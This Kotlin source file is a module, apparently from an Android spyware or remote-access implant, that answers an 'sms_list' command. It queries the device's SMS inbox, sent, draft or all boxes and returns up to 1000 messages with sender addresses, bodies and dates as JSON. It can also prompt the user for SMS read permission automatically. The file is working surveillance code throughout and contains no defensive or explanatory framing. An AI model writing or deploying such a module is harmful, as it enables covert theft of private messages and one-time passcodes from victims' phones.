package com.platform.agent.modules

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.net.Uri
import android.provider.Telephony
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject

object SmsListModule : ImplantModule {
    override val commandName = "sms_list"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val autoPrompt = params.optBoolean("auto_prompt_permission", true)
        ModulePermissions.requireReadSms(context, autoPrompt = autoPrompt) {
            try { execute(context, params) } catch (_: Exception) {}
        }?.let { return it }

        val box = params.optString("box", "inbox").lowercase()
        val contentUri: Uri = when (box) {
            "inbox" -> Telephony.Sms.Inbox.CONTENT_URI
            "sent" -> Telephony.Sms.Sent.CONTENT_URI
            "draft", "drafts" -> Telephony.Sms.Draft.CONTENT_URI
            "all" -> Telephony.Sms.CONTENT_URI
            else -> return JSONObject().put("ok", false).put("error", "invalid_sms_box").put("box", box)
        }

        val limit = params.optInt("limit", 100).coerceIn(1, 1000)
        val sinceMs = params.optLong("since_ms", 0L).coerceAtLeast(0L)
        val selection = if (sinceMs > 0L) "${Telephony.Sms.DATE} >= ?" else null
        val selectionArgs = if (sinceMs > 0L) arrayOf(sinceMs.toString()) else null
        val messages = JSONArray()

        return try {
            context.contentResolver.query(
                contentUri,
                arrayOf(
                    Telephony.Sms._ID,
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.READ,
                    Telephony.Sms.TYPE
                ),
                selection,
                selectionArgs,
                "${Telephony.Sms.DATE} DESC"
            )?.use { cursor ->
                val idIdx = cursor.getColumnIndex(Telephony.Sms._ID)
                val addrIdx = cursor.getColumnIndex(Telephony.Sms.ADDRESS)
                val bodyIdx = cursor.getColumnIndex(Telephony.Sms.BODY)
                val dateIdx = cursor.getColumnIndex(Telephony.Sms.DATE)
                val readIdx = cursor.getColumnIndex(Telephony.Sms.READ)
                val typeIdx = cursor.getColumnIndex(Telephony.Sms.TYPE)

                var count = 0
                while (cursor.moveToNext() && count < limit) {
                    val msgType = if (typeIdx >= 0) cursor.getInt(typeIdx) else 0
                    messages.put(
                        JSONObject()
                            .put("id", if (idIdx >= 0) cursor.getLong(idIdx) else -1L)
                            .put("address", if (addrIdx >= 0) cursor.getString(addrIdx) ?: "" else "")
                            .put("body", if (bodyIdx >= 0) cursor.getString(bodyIdx) ?: "" else "")
                            .put("date", if (dateIdx >= 0) cursor.getLong(dateIdx) else 0L)
                            .put("read", if (readIdx >= 0) cursor.getInt(readIdx) != 0 else false)
                            .put("type", msgType)
                            .put("box", box)
                    )
                    count += 1
                }
            } ?: return JSONObject().put("ok", false).put("error", "sms_cursor_null")

            JSONObject()
                .put("ok", true)
                .put("box", box)
                .put("count", messages.length())
                .put("messages", messages)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "security_exception: ${ex.message ?: "sms_read_denied"}")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "sms_query_failed")
        }
    }
}
